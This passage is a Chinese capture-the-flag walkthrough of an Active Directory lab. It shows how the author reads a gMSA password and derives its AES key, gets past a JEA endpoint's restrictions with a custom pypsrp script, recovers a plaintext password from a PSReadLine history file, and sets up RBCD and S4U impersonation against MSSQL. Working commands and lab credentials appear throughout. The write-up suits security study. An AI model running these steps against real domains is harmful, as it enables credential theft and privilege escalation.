属性，谁就能转。默认 Domain Admins / Enterprise Admins 有权限，普通用户没有；另外对象Owner 默认有隐式 WriteDACL，可以改 ACL 给自己加权限。这里的链条是：gMSA Managers 的Owner 是 PING\IT，c.roberts 是 PING\IT 成员，所以他对这个组有隐式改 DACL 的权限
前面add genericAll 又给 c.roberts 加了这个组的完全控制，于是改 groupType 和改 member属性都变成合法的了

搞清楚了后，我们查看一下添加后的组的groupType

```
┌──(root㉿kali)-[~]
└─# proxychains4 -q bloodyAD --host dc2.pong.htb -d pong.htb -k get object "$GRP" --attr groupType

distinguishedName: CN=gMSA Managers,CN=Users,DC=pong,DC=htb
groupType: -2147483644
```

三种组作用域的规则：

| 作用域          | 能包含的成员                     | 权限能授予给 | 可以转换到                          | groupType 值 |
| ------------ | -------------------------- | ------ | ------------------------------ | ----------- |
| Global       | 同域的账户和全局组                  | 林内任意域  | Universal（如果它不是其他 Global 组的成员） | 0x00000002  |
| Domain Local | 任意域/林的账户、全局组、通用组（域本地组只能同域） | 只能本域   | Universal（如果成员里没有域本地组）         | 0x00000004  |
| Universal    | 同林任意域的账户、全局组、通用组           | 任意域/林  | Global（如果没通用组成员）或 Domain Local | 0x00000008  |
`-2147483644` 转成十六进制是 `0x80000004`，最高位 `0x80000000` 是安全组标志，低位 `0x00000004` 表示 Domain Local；前面那个 `-2147483646` 才是 `0x80000002`（Global）。对着表看就清楚了，这里确实绕，学到了新知识有点难度📖

# 4.1 读取 Pong_gMSA$ 与 AES256 key

加完组后我们的c.roberts就有直接读gMSA的权限了，尝试运行

```
┌──(root㉿kali)-[~]
└─# proxychains4 -q bloodyAD --host dc2.pong.htb -d pong.htb -k get object \
    'CN=Pong_gMSA,CN=Managed Service Accounts,DC=pong,DC=htb' \
    --attr msDS-ManagedPassword,sAMAccountName,distinguishedName

distinguishedName: CN=Pong_gMSA,CN=Managed Service Accounts,DC=pong,DC=htb
msDS-ManagedPassword.NT: 7d1e1a97e1a2d89d0d9ced5709850b3a
msDS-ManagedPassword.B64ENCODED: LYEYJry5953wBwXb2WAg//pxM1MDqMK/OAp+9VGUFw/mJk5i3h/M/AyXUyh+xwlqTiUHF0T7ItEj5i6XcA+QJZpHkePG5Iwz8IEuZMbnTQqa+Q07yTBgB3eppfN6ee3foXBvi5jlrgYQzHg2kpwvuTES96csirLC+TotpONMCOAbqQg9URwkZDFObZYS++JZcNIyUMzVb+k8kiySXIGvyLlzn9mAKf4YrY6Lc5Gns5KUDh3W1Jxwp6+k8uEpzP3OmcPBMJ/q+zRsWKou8gxcsSukXJCURVbC5pRd5NhlPgFkdRwHGO9Fsb1GrQX1tLPlHEQcRGyn3eTdqpQbIc7IzA==
sAMAccountName: Pong_gMSA$
```
![](asert/Pasted%20image%2020261220191740.png)

```
import base64  
from impacket.krb5.crypto import _enctype_table  
  
managed_password_b64 = "LYEYJry5953wBwXb2WAg//pxM1MDqMK/OAp+9VGUFw/mJk5i3h/M/AyXUyh+xwlqTiUHF0T7ItEj5i6XcA+QJZpHkePG5Iwz8IEuZMbnTQqa+Q07yTBgB3eppfN6ee3foXBvi5jlrgYQzHg2kpwvuTES96csirLC+TotpONMCOAbqQg9URwkZDFObZYS++JZcNIyUMzVb+k8kiySXIGvyLlzn9mAKf4YrY6Lc5Gns5KUDh3W1Jxwp6+k8uEpzP3OmcPBMJ/q+zRsWKou8gxcsSukXJCURVbC5pRd5NhlPgFkdRwHGO9Fsb1GrQX1tLPlHEQcRGyn3eTdqpQbIc7IzA=="  
pw     = base64.b64decode(managed_password_b64)  
salt   = b"PONG.HTBhostpong_gmsa.pong.htb"  
cipher = _enctype_table[18]   # aes256-cts-hmac-sha1-96  
  
  
aes256 = cipher.string_to_key(pw.decode("utf-16-le", "replace"), salt, None).contents.hex()  
print(aes256)
```
算aes256
```
eef5aa25378bd66d6b2957f2ce4f0ec1cb4970da6602c90dceaa8d37516cce7f
```
![](asert/Pasted%20image%2020261220192256.png)
测试一下对不对
```
proxychains4 -q impacket-getTGT 'pong.htb/Pong_gMSA$' \
  -aesKey eef5aa25378bd66d6b2957f2ce4f0ec1cb4970da6602c90dceaa8d37516cce7f -dc-ip 192.168.2.2
  
  
┌──(root㉿kali)-[~]
└─# proxychains4 -q impacket-getTGT 'pong.htb/Pong_gMSA$' \
  -aesKey eef5aa25378bd66d6b2957f2ce4f0ec1cb4970da6602c90dceaa8d37516cce7f -dc-ip 192.168.2.2
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Saving ticket in Pong_gMSA$.ccache
```
然后导入凭据
`export KRB5CCNAME='Pong_gMSA$.ccache'`

这里讲一下Pirate那篇里没有说的一个知识点：
gMSA 是什么？

 gMSA 全称 Group Managed Service Account（组托管服务账户），是 AD里专门给服务/应用跑的账户，名字一般以 $结尾，长得像计算机账户。它和普通用户最大的区别是密码不由人设置，而是由 AD 的KDS（密钥分发服务）自动生成、自动轮换（默认 30天一次），密码是一大串随机字节，管理员平时也看不到明文，服务运行时由 Windows自动向域控要当前密码，以这个账户身份启动进程

 Pong_gMSA$ 是 pong.htb 域里的一个服务账户，域本身没有一个叫“pong密码”的东西，它是众多账户中的一个，只服务于特定用途，前面查它的属性时描述写得很清楚：JEA Enabled gMSA on DC1，也就是它被用来在 ping 的 DC1 上运行 JEA 端点 restricted，它的sAMAccountName 是 Pong_gMSA$，但 CN 是 Pong_gMSA（没有 $）

 用获取的Pong_gMSA$.ccache票据测试SMB身份认证成功
```
┌──(root㉿kali)-[~]
└─# proxychains4 -q nxc smb dc2.pong.htb --use-kcache
SMB         dc2.pong.htb    445    dc2              [*]  x64 (name:dc2) (domain:pong.htb) (signing:True) (SMBv1:False) (NTLM:False)
SMB         dc2.pong.htb    445    dc2              [+] PONG.HTB\Pong_gMSA$ from ccache
```

# 4.2 Pong_gMSA$ 与 DC1 的 JEA 端点

然后打到这里我有点懵了，搜集到的信息太多了，接下来都不知道具体怎么打了😭借鉴大佬的wp整理一下链路

```
DC2 (pong.htb) 的 gMSA 账户 Pong_gMSA$
    └─ 属于 pong 域，但被配置在 DC1 (ping.htb) 上跑 JEA restricted 端点
          └─ 用它的 TGT 跨林回 DC1，以 Pong_gMSA$ 身份登 JEA
                └─ 读 Pong_gMSA$ 在 DC1 的 profile / PSReadLine 历史
                      └─ 拿到 DC2 用户 c.carlssen 的明文密码   ← 又回到 DC2
                            └─ WinRM DC2 → user.txt
                                  └─ DC2 本地/域内提权：RBCD → MSSQL → SYSTEM
                                        └─ DCSync r.martinelli → 回 ping 拿 root
```
所以我没有选择直接拿这个身份去扫DC2，先看一下身份在哪台机器上被使用，看看权限什么的
WinRM登陆
```
KRB5CCNAME='Pong_gMSA$.ccache' proxychains4 -q evil-winrm-py -i dc1.ping.htb -k


WSManFault message. (Code: 5, Machine: dc1.ping.htb, Reason: Access is denied.)
```
回看 DC1 上的 `JEA.pssc`：端点叫 `restricted`，而且账户描述就是 “JEA Enabled gMSA on DC1”，所以这个账户只被允许连 `restricted` 端点，不能用默认 WinRM

## 4.3 连接restricted端点

我这里用工具死活连不上，让ai帮我写了个交互脚本

```
# jea.py
# 依赖：pip install 'pypsrp[kerberos]'
# 用法：KRB5CCNAME='Pong_gMSA$.ccache' proxychains4 -q python jea.py dc1.ping.htb restricted
import sys
from pypsrp.wsman import WSMan
from pypsrp.powershell import PowerShell, RunspacePool

SERVER, config = sys.argv[1], sys.argv[2]

def run(pool, cmd):
    ps = PowerShell(pool)
    ps.add_script(cmd)
    try:
        out = ps.invoke()
    except Exception as e:
        print(f"[-] {type(e).__name__}: {e}")
        return []
    for line in out:
        print(line)
    if ps.had_errors:
        for e in ps.streams.error:
            print(f"[err] {e}")
    return out

wsman = WSMan(SERVER, ssl=False, auth="kerberos", encryption="auto", cert_validation=False)
with RunspacePool(wsman, configuration_name=config) as pool:
    while True:
        try:
            cmd = input(f"[{config}]> ").strip()
        except (EOFError, KeyboardInterrupt):
            break
        if cmd in ("exit", "quit"):
            break
        if cmd:
            run(pool, cmd)
```

我这里用base写进去的
```
┌──(root㉿kali)-[~]
└─# echo 'aW1wb3J0IHN5cwpmcm9tIHB5cHNycC53c21hbiBpbXBvcnQgV1NNYW4KZnJvbSBweXBzcnAucG93ZXJzaGVsbCBpbXBvcnQgUG93ZXJTaGVsbCwgUnVuc3BhY2VQb29sCgpTRVJWRVIsIGNvbmZpZyA9IHN5cy5hcmd2WzFdLCBzeXMuYXJndlsyXQoKZGVmIHJ1bihwb29sLCBjbWQpOgogICAgcHMgPSBQb3dlclNoZWxsKHBvb2wpCiAgICBwcy5hZGRfc2NyaXB0KGNtZCkK' >> /root/jea.b64

┌──(root㉿kali)-[~]
└─# echo 'ICAgIHRyeToKICAgICAgICBvdXQgPSBwcy5pbnZva2UoKQogICAgZXhjZXB0IEV4Y2VwdGlvbiBhcyBlOgogICAgICAgIHByaW50KGYiWy1dIHt0eXBlKGUpLl9fbmFtZV9ffToge2V9IikKICAgICAgICByZXR1cm4gW10KICAgIGZvciBsaW5lIGluIG91dDoKICAgICAgICBwcmludChsaW5lKQogICAgaWYgcHMuaGFkX2Vycm9yczoKICAgICAgICBmb3IgZSBpbiBwcy5z' >> /root/jea.b64
echo 'dHJlYW1zLmVycm9yOgogICAgICAgICAgICBwcmludChmIltlcnJdIHtlfSIpCiAgICByZXR1cm4gb3V0Cgp3c21hbiA9IFdTTWFuKFNFUlZFUiwgc3NsPUZhbHNlLCBhdXRoPSJrZXJiZXJvcyIsIGVuY3J5cHRpb249ImF1dG8iLCBjZXJ0X3ZhbGlkYXRpb249RmFsc2UpCndpdGggUnVuc3BhY2VQb29sKHdzbWFuLCBjb25maWd1cmF0aW9uX25hbWU9Y29uZmlnKSBhcyBw' >> /root/jea.b64
echo 'b29sOgogICAgd2hpbGUgVHJ1ZToKICAgICAgICB0cnk6CiAgICAgICAgICAgIGNtZCA9IGlucHV0KGYiW3tjb25maWd9XT4gIikuc3RyaXAoKQogICAgICAgIGV4Y2VwdCAoRU9GRXJyb3IsIEtleWJvYXJkSW50ZXJydXB0KToKICAgICAgICAgICAgYnJlYWsKICAgICAgICBpZiBjbWQgaW4gKCJleGl0IiwgInF1aXQiKToKICAgICAgICA
gICAgYnJlYWsKICAgICAgICBp' >> /root/jea.b64
echo 'ZiBjbWQ6CiAgICAgICAgICAgIHJ1bihwb29sLCBjbWQpCg==' >> /root/jea.b64
base64 -d /root/jea.b64 > /root/jea.py
wc -l /root/jea.py
32 /root/jea.py

┌──(root㉿kali)-[~]
└─# export PATH="/opt/evilwinrm/bin:$PATH"

┌──(root㉿kali)-[~]
└─# export KRB5CCNAME='/root/Pong_gMSA$.ccache'

┌──(root㉿kali)-[~]
└─# sudo /root/synctime.sh
DC time: 2026-12-20T20:28:58
Sun Dec 20 08:28:58 PM UTC 2026
Sun Dec 20 08:28:58 PM UTC 2026

```

## 4.4 从 PSReadLine 历史拿到 c.carlssen

省略了我收集信息的过程，这里直接去读PSReadLine 历史文件

```
┌──(root㉿kali)-[~]
└─# proxychains4 -q python jea.py dc1.ping.htb restricted
[restricted]> &{ cmd.exe /c type "C:\Users\Pong_gMSA$\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" }
ls
ls -force
hostname
whoami
whoami /all
Get-ExecutionPolicy
Set-ExecutionPolicy RemoteSigned -Scope CurrentUser
Get-Help Get-Process
Get-Process
Get-Process | Sort-Object CPU -Descending
Get-Service
Get-Service | Where-Object Status -eq "Running"
Get-Service | Where-Object StartType -eq "Automatic"
gci
gci C:\
Getchilditem \Windows
Set-Location C:\Users\
ls
cd.\Public
ls
cd C:\
gic -Recurse -ErrorAction SilentlyContinue
gci -Recurse -ErrorAction SilentlyContinue
Get-ChildItem -Filter *.log
Get-ChildItem -Recurse -Include *.txt
Clear-Host
Get-Command
Get-Command *service*
Get-Command *process*
Get-CimInstance Win32_OperatingSystem
Get-CimInstance Win32_ComputerSystem
Get-CimInstance Win32_Process
Get-CimInstance Win32_LogicalDisk
Get-CimInstance Win32_BIOS
Get-Alias
Get-History
ipconfig
ipconfig /all
ping google.com
netstat -ano
Test-NetConnection google.com
Test-NetConnection google.com -Port 443
Get-DnsClientServerAddress
Set-DnsClientServerAddress -InterfaceAlias "Ethernet" -ServerAddresses 8.8.8.8
tasklist
tasklist /v
ls
ls -force
Get-Process explorer
Get-EventLog -LogName System -Newest 20
Get-EventLog -LogName Application -Newest 20
Get-WinEvent -LogName Security -MaxEvents 10
Clear-EventLog -LogName Application
$env:Path
Get-PSDrive
Get-PSProvider
Get-
Get-Module -ListAvailable
Import-Module ActiveDirectory
Get-ADDomain
Get-ADUser -Filter *
Get-ADUser -Identity Administrator
Get-ADGroup -Filter * -Server pong.htb
Getadgroup
Get-adgroup "remote management users" -server pong.htb
$c = New-object System.management.automation.pscredential("pong\c.carlssen,$(convertto-securestring -asplaintext -force "A()DUJ!@414"))
Enter-pssession -computername dc2.pong.htb -credential $c
Get-ADComputer -Filter *
Get-ADUser -Filter * | Select-Object Name
Get-ADUser -Filter * | Export-Csv users.csv -NoTypeInformation
Import-Csv users.csv
gc -raw users.csv
cd C:\Temp
Copy-Item users.csv backup_users.csv
Move-Item backup_users.csv archive_users.csv
rm -f *.csv
Get-ScheduledTask
Get-ScheduledTask | Where-Object State -eq "Ready"
Restart-Service spooler
Stop-Service spooler
Start-Service spooler
Set-Service spooler -StartupType Automatic
Get-Service spooler
Get-Process powershell
Get-Process pwsh
$PSVersionTable
Get-Host
Clear-History
Get-History
Measure-Command { Get-Process }
ForEach ($i in 1..10) { Write-Output $i }
1..10 | ForEach-Object { $_ * 2 }
1..10 | Where-Object { $_ -gt 5 }
$numbers = 1..100
$numbers | Measure-Object -Sum
$numbers | Measure-Object -Average
$numbers | Sort-Object -Descending
$numbers | Select-Object -First 10
Get-ChildItem HKLM:\Software
Get-ChildItem HKCU:\Software
Get-Command -Module Microsoft.PowerShell.Management
Save-Help -DestinationPath C:\Help
Get-PSReadLineOption
Set-PSReadLineOption -PredictionSource History
Clear-Host
iwr -useb https://github.com/fleschutz/PowerShell/blob/main/scripts/play-mission-impossible.ps1

Exit
[restricted]>
```

历史里最显眼的就是这条 `$c = New-object System.management.automation.pscredential("pong\c.carlssen,$(convertto-securestring -asplaintext -force "A()DUJ!@414"))` 和下面的 `Enter-pssession -computername dc2.pong.htb -credential $c`，虽然那条命令本身的引号写错了实际跑不通，但密码是明文的，所以 `pong\c.carlssen` 的密码就是 `A()DUJ!@414`。

这里也能看出 JEA 弱配置的问题：端点虽然设成了 `ConstrainedLanguage`，直接敲 `Get-Content` 读文件没有输出，但把 `cmd.exe /c type ...` 放进 `&{}` 脚本块里就能执行并读到完整历史，`whoami` 直接敲不行、`&{ whoami }` 却可以，说明这个端点虽然有命令白名单，但没挡住脚本块和外部程序调用。`Pong_gMSA$` 平时用 `Enter-PSSession` 连 DC2，把密码直接写在命令行里，结果全留在了 PSReadLine 历史文件里，这一下就把 Pong_gMSA$ 的访问权限变成了 c.carlssen 的凭据。

# 5 登录DC2拿user.txt😭

终于见到user了😭
```
┌──(root㉿kali)-[~]
└─# proxychains4 -q impacket-getTGT 'pong.htb/c.carlssen:A()DUJ!@414' -dc-ip 192.168.2.2
Impacket v0.13.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Saving ticket in c.carlssen.ccache

┌──(root㉿kali)-[~]
└─# sudo /root/synctime.sh
DC time: 2026-12-20T20:48:13
Sun Dec 20 08:48:13 PM UTC 2026
Sun Dec 20 08:48:13 PM UTC 2026

┌──(root㉿kali)-[~]
└─# export KRB5CCNAME=/root/c.carlssen.ccache

┌──(root㉿kali)-[~]
└─# proxychains4 -q kinit 'c.carlssen@PONG.HTB'
Password for c.carlssen@PONG.HTB:

┌──(root㉿kali)-[~]
└─# klist
Ticket cache: FILE:/root/c.carlssen.ccache
Default principal: c.carlssen@PONG.HTB

Valid starting       Expires              Service principal
12/20/2026 15:48:27  12/21/2026 01:48:27  krbtgt/PONG.HTB@PONG.HTB
        renew until 12/21/2026 15:48:22

┌──(root㉿kali)-[~]
└─# export KRB5CCNAME=/root/c.carlssen.ccache

┌──(root㉿kali)-[~]
└─# proxychains4 -q evil-winrm -i dc2.pong.htb -r pong.htb

Evil-WinRM shell v3.7

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint

*Evil-WinRM* PS C:\Users\C.Carlssen\Documents>
*Evil-WinRM* PS C:\Users\C.Carlssen\Documents> type C:\Users\C.Carlssen\Desktop\user.txt
374fca1fd799cc4533d2a6dc797f16b9
*Evil-WinRM* PS C:\Users\C.Carlssen\Documents>
```

![](asert/Pasted%20image%2020261220210540.png)

拿到 c.carlssen 的密码后用 `kinit` 拿了一张 `c.carlssen@PONG.HTB` 的 TGT，因为前面已经同步过时间，AES 票顺利到手。c.carlssen 在 `Remote Management Users` 组里，可以正常 WinRM 登录 DC2，所以直接用 Kerberos 连上了，读完 user.txt；它另一个 `IT Service Admins` 组后面会带来对服务账户的 GenericWrite 权限，这才是提权点

# 6.1 PONG 域提权到 SYSTEM

老规矩先收集信息，枚举一下

```
*Evil-WinRM* PS C:\Users\C.Carlssen\Documents> whoami /all

USER INFORMATION
----------------

User Name       SID
=============== ==============================================
pong\c.carlssen S-1-5-21-2410575906-3092493790-2123333151-1110


GROUP INFORMATION
-----------------

Group Name                                 Type             SID                                            Attributes
========================================== ================ ============================================== ==================================================
Everyone                                   Well-known group S-1-1-0                                        Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users            Alias            S-1-5-32-580                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access Alias            S-1-5-32-554                                   Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                       Well-known group S-1-5-2                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15                                       Mandatory group, Enabled by default, Enabled group
pong\IT Service Admins                     Group            S-1-5-21-2410575906-3092493790-2123333151-1108 Mandatory group, Enabled by default, Enabled group
Authentication authority asserted identity Well-known group S-1-18-1                                       Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level     Label            S-1-16-8192


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled


USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
*Evil-WinRM* PS C:\Users\C.Carlssen\Documents> netstat -ano | findstr LISTEN
  TCP    0.0.0.0:88             0.0.0.0:0              LISTENING       620
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       888
  TCP    0.0.0.0:389            0.0.0.0:0              LISTENING       620
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:464            0.0.0.0:0              LISTENING       620
  TCP    0.0.0.0:593            0.0.0.0:0              LISTENING       888
  TCP    0.0.0.0:636            0.0.0.0:0              LISTENING       620
  TCP    0.0.0.0:1433           0.0.0.0:0              LISTENING       848
  TCP    0.0.0.0:3268           0.0.0.0:0              LISTENING       620
  TCP    0.0.0.0:3269           0.0.0.0:0              LISTENING       620
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:9389           0.0.0.0:0              LISTENING       1712
  TCP    0.0.0.0:47001          0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:49664          0.0.0.0:0              LISTENING       620
  TCP    0.0.0.0:49665          0.0.0.0:0              LISTENING       528
  TCP    0.0.0.0:49666          0.0.0.0:0              LISTENING       1008
  TCP    0.0.0.0:49667          0.0.0.0:0              LISTENING       808
  TCP    0.0.0.0:49668          0.0.0.0:0              LISTENING       620
  TCP    0.0.0.0:49674          0.0.0.0:0              LISTENING       620
  TCP    0.0.0.0:49679          0.0.0.0:0              LISTENING       608
  TCP    0.0.0.0:51430          0.0.0.0:0              LISTENING       1692
  TCP    0.0.0.0:51468          0.0.0.0:0              LISTENING       1940
  TCP    0.0.0.0:58344          0.0.0.0:0              LISTENING       620
  TCP    127.0.0.1:53           0.0.0.0:0              LISTENING       1692
  TCP    192.168.2.2:53         0.0.0.0:0              LISTENING       1692
  TCP    192.168.2.2:139        0.0.0.0:0              LISTENING       4
  TCP    [::]:88                [::]:0                 LISTENING       620
  TCP    [::]:135               [::]:0                 LISTENING       888
  TCP    [::]:445               [::]:0                 LISTENING       4
  TCP    [::]:464               [::]:0                 LISTENING       620
  TCP    [::]:593               [::]:0                 LISTENING       888
  TCP    [::]:1433              [::]:0                 LISTENING       848
  TCP    [::]:5985              [::]:0                 LISTENING       4
  TCP    [::]:9389              [::]:0                 LISTENING       1712
  TCP    [::]:47001             [::]:0                 LISTENING       4
  TCP    [::]:49664             [::]:0                 LISTENING       620
  TCP    [::]:49665             [::]:0                 LISTENING       528
  TCP    [::]:49666             [::]:0                 LISTENING       1008
  TCP    [::]:49667             [::]:0                 LISTENING       808
  TCP    [::]:49668             [::]:0                 LISTENING       620
  TCP    [::]:49674             [::]:0                 LISTENING       620
  TCP    [::]:49679             [::]:0                 LISTENING       608
  TCP    [::]:51430             [::]:0                 LISTENING       1692
  TCP    [::]:51468             [::]:0                 LISTENING       1940
  TCP    [::]:58344             [::]:0                 LISTENING       620
  TCP    [::1]:53               [::]:0                 LISTENING       1692
*Evil-WinRM* PS C:\Users\C.Carlssen\Documents> Get-ChildItem C:\Users\C.Carlssen -Recurse -ErrorAction
Missing an argument for parameter 'ErrorAction'. Specify a parameter of type 'System.Management.Automation.ActionPreference' and try again.
At line:1 char:44
+ Get-ChildItem C:\Users\C.Carlssen -Recurse -ErrorAction
+                                            ~~~~~~~~~~~~
    + CategoryInfo          : InvalidArgument: (:) [Get-ChildItem], ParameterBindingException
    + FullyQualifiedErrorId : MissingArgument,Microsoft.PowerShell.Commands.GetChildItemCommand
*Evil-WinRM* PS C:\Users\C.Carlssen\Documents> SilentlyContinue
The term 'SilentlyContinue' is not recognized as the name of a cmdlet, function, script file, or operable program. Check the spelling of the name, or if a path was included, verify that the path is correct and try again.
At line:1 char:1
+ SilentlyContinue
+ ~~~~~~~~~~~~~~~~
    + CategoryInfo          : ObjectNotFound: (SilentlyContinue:String) [], CommandNotFoundException
    + FullyQualifiedErrorId : CommandNotFoundException
*Evil-WinRM* PS C:\Users\C.Carlssen\Documents> Get-ChildItem C:\ -ErrorAction SilentlyContinue


    Directory: C:\


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         4/20/2026   1:25 PM                inetpub
d-----          5/8/2021   1:15 AM                PerfLogs
d-r---         1/16/2026   6:40 AM                Program Files
d-----         1/16/2026   6:39 AM                Program Files (x86)
d-r---          2/5/2026   5:40 AM                Users
d-----         4/21/2026   1:07 PM                Windows


*Evil-WinRM* PS C:\Users\C.Carlssen\Documents>
```

c.carlssen 属于 `Remote Management Users` 和 `IT Service Admins`
`netstat` 看到 DC2 监听了 `0.0.0.0:1433`，说明有 MSSQL，而 DC1 对外没开 1433，内网服务，home目录和根目录没什么文件

看来看去好像就这一个MSSQL，跑一下ACL看一下

```
┌──(root㉿kali)-[~]
└─# proxychains4 -q bloodyAD --host dc2.pong.htb -d pong.htb -k get writable --transitive | tee /root/logs/carlssen-writable.txt
[+] Forest trusts fetched, performing transitive trust search


distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=pong,DC=htb
permission: WRITE

distinguishedName: CN=C.Carlssen,CN=Users,DC=pong,DC=htb
permission: WRITE

distinguishedName: CN=svc_sql,OU=Service Accounts,DC=pong,DC=htb
permission: WRITE

distinguishedName: CN=svc_print,OU=Service Accounts,DC=pong,DC=htb
permission: WRITE

distinguishedName: CN=svc_ldap,OU=Service Accounts,DC=pong,DC=htb
permission: WRITE

distinguishedName: DC=pong.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=pong,DC=htb
permission: CREATE_CHILD

distinguishedName: DC=_msdcs.pong.htb,CN=MicrosoftDNS,DC=ForestDnsZones,DC=pong,DC=htb
permission: CREATE_CHILD

distinguishedName: CN=S-1-5-11,CN=ForeignSecurityPrincipals,DC=ping,DC=htb
permission: WRITE

distinguishedName: DC=ping.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=ping,DC=htb
permission: CREATE_CHILD

distinguishedName: DC=_msdcs.ping.htb,CN=MicrosoftDNS,DC=ForestDnsZones,DC=ping,DC=htb
permission: CREATE_CHILD
```

![](asert/1d0e378a0a65b553fcb7d9a8747fedc2.png)

# 6.2 路线选择🤔

为什么是 RBCD、为什么选 svc_sql？这里有点卡住了，可能是打太久不清晰了

c.carlssen 所在 IT Service Admins 组继承下来的权限，对这三个服务账户对象可写。对用户对象有 GenericWrite/Write 权限意味着你可以改它的属性，比如写 msDS-AllowedToActOnBehalfOfOtherIdentity 做 RBCD，或者写 msDS-KeyCredentialLink 做 Shadow Credentials，或者往 servicePrincipalName 里塞东西。这明显还是 RBCD 好设置啊。

先查看一下三个 svc 账户信息和 SPN

```
┌──(root㉿kali)-[~]
└─# proxychains4 -q bloodyAD -k --host dc2.pong.htb -d pong.htb get search \
  --filter '(servicePrincipalName=MSSQLSvc*)' --attr sAMAccountName,servicePrincipalName

distinguishedName: CN=svc_sql,OU=Service Accounts,DC=pong,DC=htb
sAMAccountName: svc_sql
servicePrincipalName: mssqlsvc/dc2.pong.htb
```

确认了就是 svc_sql 的 mssqlsvc/dc2.pong.htb

确认 SPN 之后还要决定用哪种写权限、选哪个账户、冒充谁。对用户对象的 GenericWrite/Write 可以改很多属性，比如写 `msDS-KeyCredentialLink` 做 Shadow Credentials，或者往 `servicePrincipalName` 里加东西做 Kerberos 攻击，但这里最合适的是写 `msDS-AllowedToActOnBehalfOfOtherIdentity` 做 RBCD，因为它配置简单、可逆，而且我们手里已经有 `Pong_gMSA$` 这个 gMSA/机器类账户，它有 AES256 key 和 TGT，适合作为S4U2Self/S4U2Proxy 的委派账户；普通用户 c.carlssen 自己是不能当委派来源的

三个 svc 账户里选 svc_sql 是因为只有它注册了 SPN `mssqlsvc/dc2.pong.htb`，而且 DC2 的 1433 端口在监听；svc_ldap 没有 SPN，做 RBCD 申请服务票时会报 `KDC_ERR_S_PRINCIPAL_UNKNOWN`，svc_print 也不是我们的目标服务。冒充对象不选 Administrator，是因为域管默认是敏感且不可委派的账户，S4U 会报 `KDC_ERR_BADOPTION`，所以选 Database Admins 里的 c.adam 或 p.reiner，他们是 MSSQL 的 sysadmin，冒充其中一个连数据库就是 dbo 权限

# 7 RBCD 配置与 MSSQL 提权

RBCD + S4U 的思路是先用 c.carlssen 给 svc_sql 写 msDS-AllowedToActOnBehalfOfOtherIdentity，允许 Pong_gMSA$ 冒充别人；再切到 Pong_gMSA$ 的 ccache，让它冒充 c.adam 申请 MSSQL 服务票

## 7.1 查看 Database Admins 成员并给 svc_sql 写 RBCD

```
┌──(root㉿kali)-[~]
└─# export KRB5CCNAME=/root/c.carlssen.ccache

┌──(root㉿kali)-[~]
└─# export PATH="/root/.local/bin:/usr/bin:/bin:/usr/local/bin"

# 看下 Database Admins 成员
┌──(root㉿kali)-[~]
└─# proxychains4 -q bloodyAD -k --host dc2.pong.htb -d pong.htb get search \
    --filter '(sAMAccountName=Database Admins)' --attr distinguishedName,member

distinguishedName: CN=Database Admins,CN=Users,DC=pong,DC=htb
member: CN=C.Adam,CN=Users,DC=pong,DC=htb; CN=P.Reiner,CN=Users,DC=pong,DC=htb
```

给 svc_sql 配置 RBCD，委派账户用 Pong_gMSA$

```
┌──(root㉿kali)-[~]
└─# proxychains4 -q bloodyAD --host dc2.pong.htb -d pong.htb -k add rbcd svc_sql 'Pong_gMSA$'
[!] No security descriptor has been returned, a new one will be created
[+] Pong_gMSA$ can now impersonate users on svc_sql via S4U2Proxy
[+] e.g. badS4U2proxy 'kerberos+ccache://pong.htb\None:%2Froot%2Fc.carlssen.ccache@dc2.pong.htb/?serverip=192.168.2.2&dc=192.168.2.2' 'HOST/svc_sql@pong.htb' 'Administrator@pong.htb'
┌──(root㉿kali)-[~]
└─# export KRB5CCNAME='/root/Pong_gMSA$.ccache'
```

这里 `[!] No security descriptor has been returned, a new one will be created` 不是失败，是因为 svc_sql 的 `msDS-AllowedToActOnBehalfOfOtherIdentity` 属性原来为空，bloodyAD 没读到旧的安全描述符就新建一个写进去，`[+] Pong_gMSA$ can now impersonate users on svc_sql via S4U2Proxy` 才是成功的标志

## 7.2 用 S4U 冒充 c.adam 申请 MSSQL 服务票

切到 `Pong_gMSA$` 的 ccache 做 S4U，`-spn` 要用注册时的 `mssqlsvc/dc2.pong.htb`（不带端口），`S4U2Self` 先让 `Pong_gMSA$` 拿一张冒充 c.adam 给自己的票，`S4U2Proxy` 再用这张票向 KDC 换 svc_sql 的 MSSQL 服务票，最后得到的是 `c.adam@mssqlsvc_dc2.pong.htb@PONG.HTB.ccache`，票据里的用户是 c.adam，服务是 mssqlsvc。当时打到这里有点迷了😵，其实顺着 S4U2Self 和 S4U2Proxy 两步看就清楚了

```
┌──(root㉿kali)-[~]
└─# proxychains4 -q impacket-getST -k -no-pass \
    -spn 'mssqlsvc/dc2.pong.htb' -impersonate 'c.adam' \
    'pong.htb/Pong_gMSA$' -dc-ip 192.168.2.2
